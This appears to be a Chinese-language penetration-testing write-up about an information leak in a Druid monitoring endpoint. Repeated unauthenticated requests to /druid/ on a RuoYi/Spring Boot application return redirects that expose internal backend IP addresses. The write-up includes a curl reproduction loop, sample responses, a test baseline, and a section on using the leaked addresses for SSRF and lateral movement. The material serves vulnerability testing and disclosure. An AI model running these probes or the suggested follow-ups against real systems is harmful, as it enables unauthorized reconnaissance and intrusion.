# Druid /druid/ 入口 302 Location 泄露内网后端实例地址

## 1. 前置条件
- 目标为 Spring Boot / RuoYi 系应用，前端网关（nginx / Cloudflare）把 `/<context-path>/druid/` 反代到后端。
- 后端为**多实例**部署，Druid StatViewServlet 只在部分实例注册（这是必须重复请求的原因）。
- 零凭据、零 Cookie、零自定义头。
- 本机挂代理 / fake-ip 时必须 `curl --noproxy '*'`。

## 2. 复现命令

```bash
T=https://<TARGET_HOST>
CTX=/ruoyi-pankou
for i in $(seq 1 8); do
  echo "== try$i"
  curl -sk --noproxy '*' -D - -o /dev/null "$T$CTX/druid/" \
    | grep -Ei '^(HTTP|location|content-length)'
done
```

## 3. 判据（三态，必须分清）

### 3.1 命中：Location 泄露内网实例地址
```
GET /ruoyi-pankou/druid/ HTTP/2
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0 ...

HTTP/2 302
location: http://10.182.0.43:9203/druid/index.html
content-length: 0
```
Location 出现在 RFC1918 段（10/172.16/192.168）即泄露成立。重复请求出现**两个以上不同内网 IP** → 多实例拓扑。

### 3.2 未命中：落到未注册 Druid 的实例
```
HTTP/2 404
{"timestamp":"2026-11-10T18:10:37.188+08:00","status":404,"error":"Not Found","path":"/druid/"}
```
`path` 只剩 `/druid/`，同时反证网关已剥离 `/<context-path>` 前缀、后端多实例。

### 3.3 确认 StatViewServlet 存在但被 IP 白名单
```
GET /ruoyi-pankou/druid/index.html HTTP/2
Host: <TARGET_HOST>

HTTP/2 200 (309B)
<h2>Sorry, you are not permitted to view this page.</h2>
```
- 200 + 该白名单页 → Druid 控制台确实存在，被服务端 IP 白名单拒绝。
- 404 `path=/druid/index.html` → 该次落到没注册 Druid 的实例。

> 只有 302 不能宣称「Druid 未授权访问」；必须 `/druid/index.html` 返回 200 且不是白名单页才算。

## 4. 实测基线（2026-11-10）
- `GET /ruoyi-pankou/druid/` 连打 8 次：
  - try1 → 302 `location: http://10.182.0.43:9203/druid/index.html`
  - try5 / try6 → 302 `location: http://10.182.0.42:9203/druid/index.html`
  - try2/3/4/7/8 → 404 `{"status":404,"error":"Not Found","path":"/druid/"}`
- `GET /ruoyi-pankou/druid/index.html` → 命中带 Druid 的实例时 200 / 309B `Sorry, you are not permitted to view this page.`；命中普通实例 404 `path=/druid/index.html`。
- 同一现象在两个独立时间窗复核一致（10:37–10:38 UTC 与 18:03–18:11 +08）。

## 5. 失败时的常见原因
1. **只发一次请求**：大多数实例没注册 Druid，必然 404，误判为不存在。
2. **出口 / CDN 边缘节点不同**：实测某出口连续 17 次全 404，另一出口 4/6 命中 302 → 换出口或边缘节点重试。
3. **本机代理 / fake-ip** 改写 Host/路径 → 必须 `--noproxy '*'`。
4. **网关不剥离前缀** → 同时试 `/<context-path>/druid/` 与 `/druid/`。
5. 外部直连 RFC1918 地址不通是正常的；本漏洞价值在内网拓扑与后续 SSRF / 横向目标，不在直连。

## 6. 后续利用方向
- 把泄露的 `10.x.x.x:<port>` 作为 SSRF / 内网横向的目标清单。
- 若站内存在 SSRF（如文件预览、图片抓取、URL 导入），可尝试打内网实例的 `/druid/index.html`；注意服务端 IP 白名单通常仍会拦。
- 记录实例数量与端口，辅助判断后端规模与网关转发规则。